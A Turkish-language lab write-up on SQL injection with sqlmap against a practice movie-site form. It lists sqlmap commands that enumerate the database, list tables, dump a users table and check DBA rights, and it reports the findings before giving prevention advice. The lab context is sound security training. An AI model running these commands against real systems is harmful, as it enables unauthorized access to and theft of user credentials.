# SQLMap ile SQL Enjeksiyonu (SQLi) Analizi ve Lab Notları

Bu dokümanda, bir web uygulaması üzerindeki form alanı üzerinden **SQLmap** aracı kullanılarak gerçekleştirilen zafiyet tespiti, veritabanı analizi ve korunma yöntemleri yer almaktadır.

---

## 1. Kullanılan Temel SQLMap Parametreleri

| Parametre | Açıklama |
| :--- | :--- |
| `-u <URL>` | Hedef web adresini belirtir. |
| `--forms` | Hedef sayfadaki HTML formlarını otomatik olarak ayrıştırır ve test eder. |
| `--crawl=2` | Belirtilen derinlikte site içi bağlantıları tarar. |
| `--dbs` | Sistemdeki mevcut veritabanlarını listeler. |
| `-D <veritabanı>` | Hedef veritabanını seçer. |
| `-T <tablo>` | Seçilen veritabanındaki hedef tabloyu belirtir (`-T` parametresi kullanılır). |
| `--tables` | Seçilen veritabanındaki tabloları listeler. |
| `--columns` | Seçilen tablodaki sütun adlarını listeler. |
| `--dump` | Hedeflenen tablo veya sütunlardaki verileri (ör. kullanıcı parolalarını) çeker. |
| `--current-user` | Web uygulamasının veritabanına bağlandığı aktif kullanıcıyı getirir. |
| `--is-dba` | Mevcut kullanıcının veritabanı yöneticisi (DBA) yetkisine sahip olup olmadığını kontrol eder. |
| `--batch` | Kullanıcı etkileşimi beklemeden varsayılan seçeneklerle otomatik ilerler. |

---

## 2. Laboratuvar Bulguları ve Analiz Adımları

### A. Veritabanı Tespiti
Hedef uygulama üzerindeki arama formu analiz edilerek arka plandaki veritabanı adı tespit edilmiştir:
* **Komut:** `sqlmap -u "<HEDEF_URL>" --forms --crawl=2 --dbs --batch`
* **Bulgu (Veritabanı Adı):** `just_movie`

### B. Tablo ve Veri Analizi
Tespit edilen veritabanı içerisindeki tablolar listelenmiş ve hedef kullanıcı bilgilerine ulaşılmıştır:
* **Tabloları Listeleme:** `sqlmap -u "<HEDEF_URL>" --forms --crawl=2 -D just_movie --tables --batch`
* **Tespit Edilen Tablo Sayısı:** `3`
* **Veri Çekme Komutu:** `sqlmap -u "<HEDEF_URL>" --forms --crawl=2 -D just_movie -T users --dump --batch`
* **Bulgu (`dianewils` Parolası):** `-------`

### C. Veritabanı Kullanıcı Yetkisi
Uygulamanın veritabanı bağlantı yetkileri kontrol edilmiştir:
* **Komut:** `sqlmap -u "<HEDEF_URL>" --forms --crawl=2 --current-user --is-dba --batch`
* **Bulgu (Aktif Kullanıcı ve Yetki):** `root`
* 
<img width="1280" height="862" alt="Ekran görüntüsü 2026-12-19 123910" src="https://github.com/user-attachments/assets/57f1ce69-ab4d-4d58-b1b2-f6381def0603" />
<img width="1262" height="870" alt="Ekran görüntüsü 2026-12-19 123953" src="https://github.com/user-attachments/assets/86d3436f-c70d-4d78-9fb5-721e723d5b46" />
<img width="1280" height="867" alt="Ekran görüntüsü 2026-12-19 124010" src="https://github.com/user-attachments/assets/44087f6f-9fab-4623-9401-086063149a94" />
<img width="1302" height="860" alt="Ekran görüntüsü 2026-12-19 124125" src="https://github.com/user-attachments/assets/41f49a7c-f893-408f-a3cf-30a2319b6ed3" />
<img width="1316" height="865" alt="Ekran görüntüsü 2026-12-19 124318" src="https://github.com/user-attachments/assets/a91ec05b-528a-4302-8767-f3bba90dca85" />
<img width="1290" height="868" alt="Ekran görüntüsü 2026-12-19 125647" src="https://github.com/user-attachments/assets/6921408f-77a4-4d6e-94fa-1cda052114ce" />
<img width="1356" height="872" alt="Ekran görüntüsü 2026-12-19 125705" src="https://github.com/user-attachments/assets/0ca5e882-38fe-4452-8f9d-039c19b75b3c" />
<img width="1312" height="872" alt="Ekran görüntüsü 2026-12-19 125831" src="https://github.com/user-attachments/assets/c4d1499c-24f8-47ec-910c-e7a8798740a8" />
<img width="1302" height="871" alt="Ekran görüntüsü 2026-12-19 125843" src="https://github.com/user-attachments/assets/51102eea-d9da-43b9-930a-6858a680b9c3" />



---

## 3. Zafiyetten Korunma (Önleme) Adımları
* **Parametreli Sorgular (Prepared Statements):** Kullanıcı girdileri doğrudan SQL sorgusuna eklenmemeli, güvenli parametre bağlama yöntemleri kullanılmalıdır.
* **En Az Yetki İlkesi (Principle of Least Privilege):** Web uygulamasının veritabanına bağlandığı kullanıcıya yalnızca ihtiyacı olan tablo ve işlemler için yetki verilmeli, yönetici (DBA/root) yetkisi tanımlanmamalıdır.
* **Girdi Doğrulama (Input Validation):** Kullanıcılardan alınan tüm form verileri sunucu tarafında tür ve format kontrolünden geçirilmelidir.
